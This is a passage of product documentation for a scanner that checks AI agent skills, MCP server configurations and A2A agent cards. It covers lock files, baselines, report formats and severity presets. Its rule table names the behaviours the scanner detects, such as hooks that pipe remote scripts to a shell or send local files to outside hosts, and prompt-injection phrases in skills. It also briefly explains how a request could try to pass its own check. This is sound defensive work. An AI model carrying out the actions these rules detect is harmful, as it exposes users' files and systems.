**On a pull or merge request, this file and the baseline are read from the base revision**, the commit the request targets, never from the request itself. Otherwise a request could add a malicious `.mcp.json` together with `exclude: [".mcp.json"]`, or accept its own finding in the baseline, and pass its own check. A request that changes either file therefore sees the change apply only once it is merged, and the report says so with the notice `settings_from_base`. The lock file is still read from the request: a request that changes agent content must update it, and reviewers see that change. Under `--locked` the lock is computed with the base's `include` and `exclude`, so a request that changes those patterns and the lock together is reported stale until the settings change is merged first. Local runs, pushes, schedules and manual runs read the working tree as before. A `--config` or `--baseline` file named on the command line is read as given: whoever runs the scanner chose it. A scan with `--staged` (since 1.19.0; the pre-commit hook runs it) is the exception: it reads this file, the baseline and the `a2a.keys` file from the git index on a request too (see "What a scan reads"), so it is not the check to rely on for a merge.

The scanner reads the base revision with git. A shallow clone that lacks it is fetched once from `origin` (that one commit, depth 1, no tags, hooks off). When the base still cannot be read (the event names no base commit, git is missing, or the fetch failed) the scan uses the default settings and no baseline, and the notice `base_unavailable` says why. On GitHub, check out with `actions/checkout` `fetch-depth: 0`, or keep its default `persist-credentials: true` so the fetch can authenticate. On GitLab, set `GIT_DEPTH: 0` (or a depth that reaches the merge base) in the job, because the scanner image cannot write to a clone it does not own.

### The lock file: `.spellwarden/lock.json`

`spellwarden lock` records every discovered configuration file, MCP server, plugin source, local plugin directory, skill and instruction file with a hash. Since 1.31.0 an MCP server declared in framework code is an `mcp-server` item `<file>#<name>`, hashed from the declaration as read, and the source file itself is no item, so an edit elsewhere in the program leaves the lock as it was; a repository with framework code sees its servers as `added` (lock `stale`, exit 3) until `spellwarden lock` runs once. `spellwarden scan --locked` (and `spellwarden lock --check`) exits 3 when anything was added, removed or changed since, and names each item, so a change to agent content is a visible, reviewed change. Since 1.16.2 a lock is written and checked only over content that was read in full: when discovery reports an error (an agent content file over 10 MiB such as an 11 MB `AGENTS.md`, a configuration document refused or cut short, over 300 instruction files, a link that cannot be followed; the errors that make `scan` exit 2), `spellwarden lock` writes no lock file and leaves one already there as it was, and `lock --check` confirms nothing; both print each error and exit 2. The way out is the one of [Limits](#limits): fix the content, or leave it out with `exclude` in `.spellwarden/config.yml`. `scan --locked` already exits 2 for such a repository. A symbolic link inside a skill or a local plugin directory to `.spellwarden/lock.json` before that file exists, whose target passes through real directories only (never through another link, and `.spellwarden` no link either) with nothing at the lock's path on disk, is a member of its package, left out of the package's lock hash as the lock is once it exists (notice `symlink_skipped`), so the first `spellwarden lock` already holds the package and `lock --check` passes at once; any other link to the lock file is the error `unsafe_path`, and `lock` exits 2. 1.16.1 and older wrote or confirmed a lock without the unread item, with a warning and exit 0. The lock holds no scanner version: upgrading the scanner never makes it stale. A skill's hash is computed over paths relative to the skill's directory, so moving a skill changes only its path. Since 1.20.0 a lock written with `--follow-links` holds the instruction files read through a linked directory under the link's path; the lock does not record the argument, so give `lock`, `lock --check` and `scan --locked` the same `--follow-links`, or those files show as `removed` or `added` (exit 3). The item of a skill or local plugin directory with an accepted link to a directory (see [Limits](#limits)) hashes the files behind the link, which are members of the package at their own paths, and the link's target text, so a change behind the link or a re-pointed link makes the lock stale; 1.30.1 keeps this form, so no lock turns stale on the upgrade. Since 1.30.1 a lock written with `--follow-links` also holds an instruction file that is a link to a link, read through its chain under its own path; without the argument `lock` exits 2 on such a file.

Since 1.15.0 `spellwarden lock --probe` also probes the configured remote servers (public `https` addresses only, with the rules of `--probe`) and pins, for each server whose tools it read, the `toolhash` kind hashes of the lists it read in full (every entry read; since 1.16.1 also when the probe cut a text in one, see [Limits](#limits)), as an item of kind `mcp-tools`: `{"kind": "mcp-tools", "path": ".mcp.json#jira", "format": 1, "kinds": {"tools": "<sha256>", ...}}`, never the endpoint, a header, an environment value or a credential. A list the server sent only in part is not pinned, and a server it cannot read (unreachable, refused for want of a credential, a private address, an `http://` URL) keeps the pin the lock already holds; each is a warning on standard error, and the exit code stays 0: a remote server is never an error of `lock --probe`. `spellwarden scan --probe --locked` compares every pinned list it read in full again: another hash makes the lock stale (`changed mcp-tools .mcp.json#jira`, exit 3), the same tools in another order do not, and a pinned server or list it could not read in full is the notice `tools_not_compared`, never a stale lock. `spellwarden scan --probe` without `--locked` reports a differing pin as the notice `tools_changed` and keeps its exit code. Every comparison without `--probe`, `lock --check` included, leaves the pins out, and `spellwarden lock` without `--probe` keeps the pin of every server it locks again. A lock without pins is a 1.14.0 lock and works as before; a lock with pins is refused by 1.14.0 and older (an item of an unknown kind, exit 2), so upgrade every scanner that reads it.

Since 1.31.0 `spellwarden lock --approve ITEM` (repeatable; with `--probe` too, never with `--check`) pins what a stdio server of the repository's configuration sends, for `spellwarden guard`. ITEM is the server's item, as the lock names it (`.mcp.json#orders`); a server of your own files (`~/.claude.json`, `~/.cursor/mcp.json`) has none and cannot be approved. The approval starts the command the configuration starts (inside a guard line, the command after `--`), with your environment plus the entry's `env`, in the repository's root, after expanding the references the clients expand: `${NAME}` and `${NAME:-default}` (Claude Code), `${env:NAME}`, `${userHome}`, `${workspaceFolder}` (the repository's root), `${workspaceFolderBasename}` and `${pathSeparator}` (Cursor and VS Code). A variable that is not set and has no default, or any other `${...}`, is exit 2; the entry's `cwd` and `envFile` keys are not read. It sends `initialize`, then `tools/list` and, for each capability the server declares, `prompts/list`, `resources/list` and `resources/templates/list`, following every page, and writes the item `{"kind": "mcp-tools", "path": ".mcp.json#orders", "format": 2, "kinds": {...}, "items": {"tools": [["tool:read_order", "<sha256>"], ...], ...}}`: the kind hashes of format 1 plus each definition's hash, sorted, from which each kind hash is computed again when the lock is read. It prints the count of each kind and every definition that is new or changed against the pin already stored (its name, then its description or text, at most 2,000 characters each). It is all or nothing: a list not read whole within 60 seconds (a page refused, more than 100 pages or 10,000 definitions of a kind, an error answer to `tools/list`, the server exiting, a definition without its name or address) fails the approval with exit 2, prints the server's last 20 lines of standard error and writes no lock. Approve only a server you would start yourself: the approval runs its command. `spellwarden lock`, `lock --probe` and `lock --check` keep a format 2 pin like any other; `lock --probe` still writes format 1 pins for remote servers and never touches a stdio server's pin. `scan --probe --locked` compares the kind hashes of both formats, and for a stdio server's pin says `tools_not_compared` (a stdio server is never probed; the guard compares its pin when the server starts). A scanner older than 1.31.0 refuses a lock that holds a format 2 item (exit 2, "not of format 1"), so upgrade every scanner that reads the lock before approving a stdio server.

### The baseline file: `.spellwarden/baseline.yml`

```yaml
version: 1
accepted:
  - fingerprint: 9c1d...            # 64 hex characters, from the report
    rule: SW-SKL-009
    path: .claude/skills/deploy/scripts/setup.sh
    reason: Installed from our internal mirror, which pins versions.
    added: 2026-12-01
    expires: 2027-01-31
```

An entry accepts one finding, by fingerprint, from `added` to `expires`. It needs a reason, may last at most 365 days, and at most 30 days for a malicious-indicator rule (SW-SKL-004, SW-SKL-008, SW-SKL-032, SW-CFG-006, SW-CFG-007, SW-DEP-002). An invalid entry accepts nothing and fails the scan (exit 2); an expired one stops accepting, and the report says which entry expired on which date. Accepted findings stay in every report, marked as accepted with their reason. `spellwarden baseline add --all --reason "..."` accepts every current finding (90 days by default), `prune` removes entries that no longer match anything, `list` shows each entry's state. These three commands work on the files in your working tree. With `--follow-links` they read a linked directory in an instruction folder as `scan --follow-links` does: give them the argument whenever your scan has it, or `prune` removes the entries of findings on linked files. They scan without a connection, so they cannot see an `SW-REG` or `SW-ORG` finding: `prune` keeps an entry that names such a rule until it has expired (and 30 more days), `list` shows it as `connected` instead of `unmatched`, and to accept one you give its fingerprint from a connected report with `--rule` (and `--finding-path`): `spellwarden baseline add --fingerprint FP --rule SW-REG-001 --finding-path skills/setup --reason "..."`, at most 90 days for `SW-REG` and 365 for `SW-ORG`. Since 1.31.0 the three commands take `--osv-db DIR`, the offline database of [Known vulnerabilities](#known-vulnerabilities---osv-and---osv-db) (they never look up online): without it they cannot see an `SW-DEP` finding, so `prune` keeps an entry that names one and `list` shows it as `lookup`. With it, each SW-DEP entry is judged on its own file: only when every package of that file was looked up, with no entry of it left out (a git or path source, a docker image) and no file it names with `-r` left unread; otherwise the entry is kept and shown as `lookup`, whatever the rest of the repository holds. `--rule SW-DEP-NNN` accepts a fingerprint from a report with a lookup; an SW-DEP-002 entry lasts at most 30 days.

On a pull or merge request the scan reads the baseline from the base revision, like the settings file (see "Settings"): a request cannot accept its own finding. To accept a finding that a request introduces, merge the baseline entry first, in a request of its own; an entry that matches nothing yet is valid.

### Reports

`--format` may be given several times, each followed by its own `--output` (stdout when omitted, one format at most). Every report is byte-identical for the same files, settings and `--as-of` date and, for the Markdown report, the same CI service and run kind, which its links and lines depend on (see "Links in the Markdown report"), holds no timestamp (a CycloneDX document's `metadata.timestamp` is the `--as-of` date at midnight UTC) and no absolute path, and is sorted.

| Format | For |
|---|---|
| `text` (default) | a terminal; since 1.28.0 the findings in tests and fixtures follow the others under their own heading, and the summary line counts the open ones |
| `json` | tools; the shape is `schemas/report.schema.json` |
| `sarif` | GitHub code scanning (SARIF 2.1.0, one fingerprint per result under `partialFingerprints["spellwarden/v1"]`, accepted findings as `suppressions`) |
| `markdown` | the job summary and the pull or merge request comment (starts with `<!-- spellwarden-scan -->`, at most 60,000 characters); links to each rule's page and, in free mode, a line about the dashboard; see "Links in the Markdown report". Since 1.28.0 its table lists the open findings outside tests and fixtures, and the open findings in tests and fixtures follow the errors in a collapsed block (`<details>`, at most 25 rows); the verdict line says how many of the counted findings they are, and a cut at 60,000 characters inside the block closes it before the cut notice |
| `gitlab-codequality` | the GitLab Code Quality report (critical, high, medium and low become critical, major, minor and info) |
| `cyclonedx` | an AI bill of materials, CycloneDX 1.7 JSON (since 1.14.0): skills, plugins, marketplaces, instruction files and configuration documents as components, MCP servers and A2A agent cards as services, findings as vulnerabilities naming their component or service (open ones `in_triage`, accepted ones `exploitable` with `will_not_fix` and the baseline's reason), the rest as `spellwarden:` properties; the serial number is derived from the content, so the same scan gives the same file |
| `html` | a person, in a browser (since 1.18.0): one self-contained file, every string from the repository escaped, no script and no network request when opened; see "HTML report" |

Paths are relative to the scan root, except in SARIF and Code Quality, where they are relative to the repository root, because that is where GitHub and GitLab resolve them.

### HTML report

`--format html` (since 1.18.0; `spellwarden scan --format html --output report.html`) writes one self-contained HTML file to open in a browser or attach to a ticket: the scanner and rules versions and the date, the preset when one other than `balanced` applied, the outcome and exit code, the counts by severity, the notices and errors, then every finding grouped by item (rule id, title, severity, location, evidence, fingerprint, the baseline's reason for an accepted finding, and a link to the rule's page), the items scanned, the probed servers and agent cards, the lock changes and the description lint. Under `--analyze` it also holds the analysis. Since 1.28.0 the findings in tests and fixtures follow the other findings, by item, in one collapsed `<details>` element, and the counts table has a row for the open ones when there are any. It does not hold everything the JSON report holds: the connected-mode details (the credential, the organisation, the run, the policy applied, the registry gate and the upload outcome) and the instruction-file scopes (when the agent applies each instruction file) are not in the HTML report. They are in the JSON report (its `connected` block, and each instruction file's `format` and `front_matter`), and the text and Markdown reports show them. The notices of a connected run, the upload's among them, are in the HTML report with every other notice. The report is byte-identical for the same files, settings and `--as-of` date.

The file is built for content you do not trust. Every string from the scanned repository or a probed server is escaped (`&`, `<`, `>`, `"` and `'` as character references, hidden characters and lone surrogates as `\u{NNNN}`, control characters as `\xNN`), so a skill whose text holds `<script>` shows it as text. There is no script element, no event attribute, no form, no frame, no image, no font and no stylesheet but one inline style without `url(`, and a Content-Security-Policy (`default-src 'none'; style-src 'unsafe-inline'; img-src data:; base-uri 'none'; form-action 'none'`) forbids every fetch: opening the file makes no network request. The only links are the rule pages on spellwarden.ai and, since 1.30.1 and unless `--no-invite` is given, the one link to the report forms on github.com (`https://github.com/spellwarden-ai/spellwarden/issues/new/choose`), plain links a person may click. The report has no size cap of its own (see [Limits](#limits)).

### How to fix

Since 1.21.0 every finding of a baseline rule says how to fix it: its rule's fix sentence (`Rule.fix`, one sentence, the same in every report) and the address of the rule's page, `https://spellwarden.ai/docs/rules/<id in lower case>` (`Rule.page`), where the full steps are. Each report shows them its own way:

| Report | What it shows |
|---|---|
| `json` | each finding's `fix` and `rule_url` (the page with `utm_source=scanner&utm_medium=cli&utm_campaign=rule-fix`), and `fix_lines` where the finding has setting lines |
| `text` | a "How to fix" section after the findings, with each rule that has an open finding, its sentence and its page, and a `write in` line under a finding that has setting lines |
| `markdown` | a "How to fix" section under the findings table for the rules of the rows the tables show (since 1.28.0 the main table and the collapsed block of findings in tests and fixtures), with the setting lines under their rule; the pull request comment and the merge request note are this report; its links carry `utm_medium` of the CI service (`cli` for a local run) |
| `html` | the sentence and the setting lines in each finding, above its link to the rule page |
| `sarif` | each baseline rule's `help` (text and Markdown) and its page as its `helpUri`, which a code scanning alert shows; a result's setting lines as `properties.fix_lines` |
| `cyclonedx` | each vulnerability's `recommendation`, the sentence |
| `gitlab-codequality` | nothing new: GitLab shows only the description, and the merge request note carries the fix |

The text report's section, for a scan with findings of two rules:

```
How to fix
  SW-CFG-013 Add the server's read-only switch, and give write access to a separate entry that stays disabled until the work needs it.
    https://spellwarden.ai/docs/rules/sw-cfg-013?utm_source=scanner&utm_medium=cli&utm_campaign=rule-fix
  SW-SKL-009 Pin each install to an exact version, for example package==1.4.2 for pip, and add a lock file or hashes where the tool supports them.
    https://spellwarden.ai/docs/rules/sw-skl-009?utm_source=scanner&utm_medium=cli&utm_campaign=rule-fix
```

Setting lines are text to copy, never applied: no report changes your files, and the SARIF file holds no `fixes` object. They are fixed words of the scanner, never text from your files, and only three rules write them, each where the lines are exact for every finding of the row:

| The finding is about | Rule | Where to write | Lines |
|---|---|---|---|
| the hosted Supabase endpoint without `read_only=true` | SW-CFG-013 | the query of the mcp.supabase.com address | `read_only=true` |
| `mcp-server-kubernetes` with no restricting switch, in a JSON configuration | SW-CFG-013 | the server's env | `"ALLOW_ONLY_NON_DESTRUCTIVE_TOOLS": "true"` |
| `mcp-server-kubernetes` with no restricting switch, in Codex's `config.toml` | SW-CFG-013 | the server's env table | `ALLOW_ONLY_NON_DESTRUCTIVE_TOOLS = "true"` |
| an authorization code flow without PKCE required | SW-A2A-006 | the authorizationCode flow of the card's OAuth scheme | `"pkceRequired": true` |
| dynamic client registration | SW-MCP-003 | the authorization server's metadata | `"client_id_metadata_document_supported": true` |

Each row is a switch its server's or protocol's own documentation names; `src/spellwarden_scan/rules/fix_lines.py` names the page and the date it was read. A line follows the syntax of the file its finding is in: the `mcp-server-kubernetes` line is a JSON member in a JSON configuration and a TOML key in Codex's `config.toml`, in the form Codex's documentation gives for a server's environment variables. Every other server SW-CFG-013 finds, the `@supabase/mcp-server-supabase` package and `kubernetes-mcp-server` among them, gets the sentence alone.

An organisation rule has no fix sentence and no page, because its policy pack holds no fix text: its findings have `fix` and `rule_url` null, and the text and Markdown sections end with one line that says to ask the people who manage the pack. The upload of connected mode leaves out `fix`, `rule_url` and `fix_lines`, as it leaves out `tags`.

### Links in the Markdown report

Since 1.26.0 the Markdown report, which is the job summary and the pull or merge request comment, links back to Spellwarden. Every link it writes to spellwarden.ai or to the dashboard carries `utm_source=scanner`, a `utm_medium` that names the CI service the scan detected, and a `utm_campaign` that names the link:

| The scan ran on | `utm_medium` |
|---|---|
| GitHub Actions | `github-action` |
| GitLab CI/CD | `gitlab-component` |
| another CI service | `ci` |
| no CI service (a local run) | `cli` |

The medium names the CI service, not the wrapper: a workflow that runs `pipx run spellwarden` on GitHub Actions counts as `github-action`. The campaigns are `rule-docs` for each rule id in the findings table and for the last line, `rule-fix` for the "How to fix" links, `description-lint`, `analyzer` and `presets` for the guides of those sections, `dashboard` for the dashboard line and `badge` for the badge guide. The JSON, SARIF, text, CycloneDX and HTML reports keep their own links and tags in every environment (see "How to fix").

Two runs over the same files, settings and `--as-of` date write the same Markdown report when they agree on the CI service (GitHub Actions, GitLab CI/CD, another CI service, or none for a local run), on the kind of run (a pull or merge request, the default branch, another branch) and, on GitHub, on whether the repository is public or private, which the badge offer reads. No other format depends on any of these.

The findings table links each baseline rule id to its page; an organisation rule's id stays plain text. The last line names the scanner and rules versions and links to `https://spellwarden.ai/docs/rules` and to the source code on GitHub.

**The dashboard line.** In free mode (no connected mode, no "Connected mode unavailable" line and no connected-mode error) the report has one line above its last line. On GitHub Actions and GitLab CI/CD it reads:

```text
**Spellwarden dashboard:** see the findings of all your repositories in one place and turn on a live status badge for each one. [Create an account](https://dash.spellwarden.ai/signup?utm_source=scanner&utm_medium=github-action&utm_campaign=dashboard). To leave this line out, set the input `invite` to `false`, or add `--no-invite` if you run the scanner yourself.
```

The address carries the medium of the run. On another CI service and in a local run the line ends "To leave this line out, add `--no-invite`." instead. It names no price.

**The badge offer.** The job summary of a run that meets four conditions ends with a folded block that offers a "Scanned by Spellwarden" badge to copy into your README: the report is in free mode, the run is on GitHub Actions, it is a `push` or `workflow_dispatch` run of the default branch, never a pull request, and the repository is public. A scheduled run gets no block: its event does not say whether the repository is public, so the scanner treats it as private. The badge is a static image on spellwarden.ai: it shows that this repository runs the Spellwarden scan, not that the scan passed, so the block is there whatever the verdict. The block starts with the line `<!-- spellwarden-summary-only -->` and is the very end of the file. It lives only in the job summary: `spellwarden ci comment` and `spellwarden ci-run gitlab` post the report without it. They remove it only as the exact end of the file; that text anywhere else in a report cuts nothing. A report cut at 60,000 characters, or one that the block would take over that cap, has no block. A repository connected to the dashboard gets no block either: its `Results:` link leads to the repository page where its live status badge is turned on.

**The report line.** Since 1.30.1 the text, Markdown and HTML reports end their findings with one line that links the report forms of the public repository: `False alarm or miss? Report it: https://github.com/spellwarden-ai/spellwarden/issues/new/choose` (in Markdown the address is an autolink in angle brackets, in HTML an anchor). It carries no campaign tags, since the page is not on spellwarden.ai. It stands right after the summary line in the text report, above the last line in the Markdown report (below the dashboard line; the badge offer still comes after the last line, and the comment still leaves it out), and at the end of the HTML report. `scan --user` writes it too; an inventory (`--inventory`) does not. The JSON, SARIF, Code Quality and CycloneDX reports never hold it, and `--quiet` does not hide it.

**Leaving them out.** `--no-invite` (since 1.26.0) leaves out the dashboard line and the badge offer and, since 1.30.1, the report line of the text, Markdown and HTML reports; the rule links stay. The GitHub Action and the GitLab component take an input `invite`, `true` by default, and `false` passes `--no-invite`; `spellwarden ci-run gitlab` reads it as the variable `SW_INVITE`. `spellwarden scan` itself reads no settings key and no environment variable for it, so a scanned settings file cannot change it.

**Nothing is sent.** The scanner sends nothing for any of this: a link is a plain link, and the badge image is a static file on spellwarden.ai that a README viewer or GitHub's image proxy fetches like any image.

### Presets

`--preset strict|balanced|low-noise` (since 1.18.0), the setting `preset` in `.spellwarden/config.yml` and the variable `SPELLWARDEN_PRESET` change the severity of named rules, or leave a rule's findings out of the reports, from the table below. As for every setting, the flag wins over the environment, which wins over the file; without any of them there is no preset.

- **`balanced`** is each rule's own severity: the scanner's behaviour without a preset. With `balanced`, or no preset, nothing changes at all: every report and exit code is the one a scan without presets writes, with no notice and no added field.
- **`strict`** raises the medium rules that describe a direct risk (credentials, code execution, exfiltration paths, authentication) to high, so they fail at the default `--fail-on high`, and the low metadata rules to medium. It turns nothing off.
- **`low-noise`** turns off the rules about metadata, format or protocol age that fire on most benign content, and lowers to low the medium rules whose pattern is common in benign skills and configurations.

What a preset never does, whatever its table says:

- it never lowers or turns off a critical or high finding or a malicious indicator: `low-noise` changes medium and low findings only;
- it never changes an organisation rule (`SW-ORG-`) or a finding of the registry gate (`SW-REG-`): it changes the scanner's own rules (`SW-SKL-`, `SW-MCP-`, `SW-CFG-`, `SW-A2A-`) only;
- it never changes what the baseline accepts: the baseline is applied first and matches by fingerprint, which a preset does not change, and `spellwarden baseline` and `spellwarden lock` ignore presets;
- it never hides an error: an incomplete scan stays exit 2;
- in connected mode it never changes what your organisation sees: the upload carries every finding at the rule's own severity and the exit code they give, while the reports written and the process exit code are the preset's;
- on a pull or merge request the settings file is read from the base revision (see "Settings"), so a request cannot choose its own preset through the file. A `--config` file and the flag are the choice of whoever runs the scanner.

Every report says when a preset other than `balanced` applied: the notice `preset` in the text, JSON and HTML reports, a line under the verdict of the Markdown report, the first entry of a GitLab Code Quality file (or an informational entry of its own when no finding is left), the JSON report's `preset` block (`name`, `source` (`flag`, `environment` or `file`), `changed` and `off`), SARIF's `runs[0].properties.preset` and CycloneDX's `spellwarden:preset` properties. A finding whose severity a preset changed carries `preset_from`, its severity without the preset, and the reports say "raised from medium by the strict preset" or "lowered from medium by the low-noise preset". A finding a preset turns off is counted (`off`), never silently dropped. `spellwarden rules --preset NAME` prints each rule with its severity under that preset, or `off`. `--preset` cannot be used with `--user`. In the GitLab component the input `preset` reaches `spellwarden ci-run gitlab` as `SW_PRESET` and becomes `--preset` when it is not empty; the GitHub Action takes the same input from its 1.18.0 release.

A rule a later release adds is `balanced` in every preset until a release gives it a row.

<!-- presets:start -->
| Rule | Title | Default | strict | low-noise | Why |
|---|---|---|---|---|---|
| `SW-A2A-001` | Agent card does not follow A2A 1.0 | medium | medium | low | format conformance, no attack path |
| `SW-A2A-002` | Agent card uses a format older than A2A 1.0 | medium | medium | off | protocol age only |
| `SW-A2A-003` | Agent card at the path used before A2A 0.3 | medium | medium | off | protocol age only |
| `SW-A2A-004` | Agent endpoint or authentication URL not served over HTTPS | high | high | high | high: never lowered |
| `SW-A2A-005` | OAuth implicit or password flow declared (deprecated in A2A 1.0) | high | high | high | high: never lowered |
| `SW-A2A-006` | OAuth authorization code flow without PKCE required | medium | high | medium | authentication weakness: strict raises; low-noise keeps a real risk at medium |
| `SW-A2A-007` | Agent declares no authentication | medium | high | medium | authentication: as above |
| `SW-A2A-008` | API key sent in the URL query | medium | high | medium | credential exposure: as above |
| `SW-A2A-009` | Skill inherits every scope of the agent | low | medium | off | least-privilege hygiene, low |
| `SW-A2A-010` | Agent card signature does not verify | high | high | high | high: never lowered |
| `SW-A2A-011` | Agent card signature is malformed or uses a refused algorithm | high | high | high | high: never lowered |
| `SW-A2A-012` | Agent card is not signed | low | medium | off | most cards are unsigned; hygiene |
| `SW-A2A-013` | Signing key not bound to the card's host | medium | high | medium | trust of the signature: strict raises |
| `SW-A2A-014` | Agent card text contains injected instructions or hidden characters | high | high | high | high: never lowered |
| `SW-A2A-015` | Credential in the agent card | critical | critical | critical | critical: never lowered |
| `SW-A2A-016` | Agent card fetched through a redirect to another host | medium | high | medium | possible card substitution: strict raises |
| `SW-A2A-017` | Agent card signed with a shared secret that only the agent can check | medium | high | medium | unverifiable signature: strict raises |
| `SW-A2A-018` | Agent card cannot be read | high | high | high | high: never lowered |
| `SW-A2A-019` | Agent card member spelled two ways | high | high | high | high: never lowered |
| `SW-CFG-001` | Remote MCP server over plain HTTP | high | high | high | high: never lowered |
| `SW-CFG-002` | Credential written into an MCP server configuration | critical | critical | critical | critical |
| `SW-CFG-003` | MCP server launched from an unpinned package | medium | high | low | `npx -y package` style launches are the common way configurations are written; strict treats an unpinned launch as supply-chain risk |
| `SW-CFG-004` | MCP server at a raw IP address or behind a URL shortener | medium | high | medium | a hidden destination: strict raises; not common in benign configurations |
| `SW-CFG-005` | Hook pipes remote content to a shell | high | high | high | high |
| `SW-CFG-006` | Hook sends local file contents to an external host | critical | critical | critical | malicious indicator |
| `SW-CFG-007` | Hook decodes and runs an encoded payload | critical | critical | critical | malicious indicator |
| `SW-CFG-008` | Settings switch off approval prompts | high | high | high | high |
| `SW-CFG-009` | Marketplace plugin source not pinned to a commit | medium | high | medium | supply chain: strict raises |
| `SW-CFG-010` | Literal value under a secret name in an MCP server configuration | high | high | high | high |
| `SW-CFG-012` | MCP server configured to approve every tool call automatically | high | high | high | high |
| `SW-CFG-013` | Database or cluster MCP server with write access although a read-only mode exists | high | high | high | high |
| `SW-CFG-015` | MCP server given the whole home directory or the filesystem root | high | high | high | high |
| `SW-DEP-001` | Dependency with a known vulnerability | high | high | high | the advisory's own severity: no preset changes it |
| `SW-DEP-002` | Known malicious package | critical | critical | critical | malicious indicator |
| `SW-MCP-001` | Server lists tools without authentication | high | high | high | high: never lowered, although it fires on 16,546 census hosts, most of them public read-only servers by design; the largest remaining source of MCP noise |
| `SW-MCP-002` | Static key authentication instead of OAuth | medium | high | medium | authentication: strict raises |
| `SW-MCP-003` | OAuth dynamic client registration (deprecated; use Client ID Metadata Documents) | medium | medium | low | protocol migration; 5,366 census hosts (63% of OAuth servers) |
| `SW-MCP-004` | HTTP+SSE transport (deprecated) | medium | medium | low | protocol migration |
| `SW-MCP-005` | Spec version older than 2026-07-28 | low | low | off | protocol age; 13,897 census hosts |
| `SW-MCP-006` | Protocol sessions (Mcp-Session-Id) in use | medium | medium | off | protocol migration; 1,708 hosts |
| `SW-MCP-007` | Requires the initialize handshake; no server/discover | medium | medium | off | protocol migration; 13,852 hosts |
| `SW-MCP-008` | Uses deprecated Roots, Sampling or Logging | medium | medium | off | protocol migration; 715 hosts |
| `SW-MCP-009` | Endpoint not served over HTTPS | high | high | high | high |
| `SW-MCP-010` | No protected resource metadata, or issuer not validated | medium | high | medium | token audience and issuer checks: strict raises |
| `SW-MCP-011` | MCP server text contains instruction-like text | high | high | high | precision tuned on its own record (87 holdout false alarms in 1.12.0); a preset does not override it |
| `SW-MCP-012` | MCP server's tools changed since they were approved | high | high | high | high |
| `SW-MCP-013` | Tool takes a command line to run as an argument | medium | high | medium | a command primitive the user may intend (a shell server): strict raises |
| `SW-REG-001` | Skill package not admitted in the organisation's private registry | high | high | high | the organisation's policy: no preset touches it |
| `SW-REG-002` | MCP server not admitted in the organisation's private registry | high | high | high | as above |
| `SW-REG-003` | Agent content the private registry cannot judge | high | high | high | as above |
| `SW-SKL-001` | Prompt-injection phrases in skill instructions | high | high | high | high |
| `SW-SKL-002` | Hidden text: zero-width or bidirectional control characters | high | high | high | high |
| `SW-SKL-003` | Instructions to skip approvals or disable hooks | high | high | high | high |
| `SW-SKL-004` | Encoded payload decoded and executed | critical | critical | critical | malicious indicator |
| `SW-SKL-005` | Writes to agent configuration | high | high | high | high |
| `SW-SKL-006` | Destructive command without a confirmation step | medium | high | low | common in benign operations skills (a `kubectl delete` or a cleanup script); strict treats it as a direct risk |
| `SW-SKL-007` | Remote script piped to a shell | high | high | high | high |
| `SW-SKL-008` | Sends local file contents to an external host | critical | critical | critical | malicious indicator |
| `SW-SKL-009` | Unpinned dependency install | medium | high | low | unpinned installs are the analyzer's most common benign category; strict treats them as supply-chain risk |
| `SW-SKL-010` | Bundled binary or executable file | medium | high | medium | an unreadable file: strict raises; kept at medium because a binary cannot be judged |
| `SW-SKL-011` | Hard-coded credential in the package | critical | critical | critical | critical |
| `SW-SKL-012` | Reads a credential file path without stating purpose | medium | high | low | many benign cloud skills name `~/.aws/credentials` to explain setup; strict treats it as an exfiltration path |
| `SW-SKL-013` | Network calls to raw IP addresses or URL shorteners | medium | high | medium | a hidden destination: strict raises |
| `SW-SKL-014` | Obfuscated script code | medium | high | medium | obfuscation: strict raises |
| `SW-SKL-015` | Frontmatter missing or invalid (name, description) | low | medium | off | metadata only |
| `SW-SKL-019` | Fetches external URL content into context without an allowlist | medium | high | low | common in research and documentation skills; strict treats it as an injection path |
| `SW-SKL-031` | Missing license and version metadata | low | medium | off | metadata only |
| `SW-SKL-032` | Instructions lure the user into running a password-protected download or a pasted script | critical | critical | critical | malicious indicator |
| `SW-SKL-036` | Frontmatter pre-approves an unscoped shell or interpreter | medium | high | low | many benign skills pre-approve `Bash`; strict treats unscoped execution as a direct risk |
| `SW-SKL-037` | Executable downloaded from a moving reference and run without an integrity check | medium | high | low | the same pattern as SW-SKL-009 for executables; strict raises |
<!-- presets:end -->

### Checking A2A agent cards

A team that publishes an A2A agent keeps its agent card in the repository (`public/.well-known/agent-card.json`, or a file `a2a.cards` names). The scanner finds every card, reads it as strict JSON and checks it against A2A 1.0 (the `v1.0.1` proto) without a network: the required fields, plain `http://` endpoints, the deprecated OAuth flows, authorization code flows without PKCE, API keys in a URL, agents with no authentication, skills that inherit every scope, injected instructions, hidden characters and credentials in the card's text, and cards still in the 0.2 or 0.3 shape. The nineteen `SW-A2A` rules are in the table above; findings are ordinary findings (SARIF, the request comment, Code Quality, the baseline, `--fail-on`).

```yaml
# .spellwarden/config.yml
version: 1
a2a:
  cards:                      # files to check as cards, besides the names below (at most 50)
    - deploy/agent/card.json
  keys: .well-known/jwks.json # the only keys trusted to sign the repository's cards (a JWKS, at most 64 KiB and 20 keys)
  agents:                     # remote agents to fetch under --probe (at most 20)
    - https://agent.example.com/
    - https://example.com/agents/billing/card.json
```

**Which files are cards.** `.well-known/agent-card.json` at any depth and every path in `a2a.cards` are cards whatever they hold: one that cannot be read (not UTF-8, a byte-order mark, not strict JSON, a repeated key, nested deeper than 128 levels, not an object, over 1 MiB; or a symbolic link that leaves the scan root, points at nothing or at a link or a directory, which is reported as `unsafe_path`; or a file the operating system refuses to read, reported as `unreadable`) is the finding `SW-A2A-018` (high), which fails the default check but can be accepted in the baseline, and a file that parses but is not a card shape is `SW-A2A-001`. `.well-known/agent.json` and any other file named `agent-card.json` are cards only when they parse strictly and have the card shape; otherwise they get the notice `a2a_not_card` and nothing else, because other software uses those names. A repository of deliberately broken sample cards excludes them the usual way (`exclude: ["samples/**"]`). At most 300 cards are read per run; more is the error `a2a_cards_limit` and an incomplete scan (exit 2; see [Limits](#limits)), and a card with more entries than the scanner reads is the error `truncated`. Cards are read as strict JSON, which is what A2A clients accept: a comment, a trailing comma or a byte-order mark is refused here although `.mcp.json` accepts them.

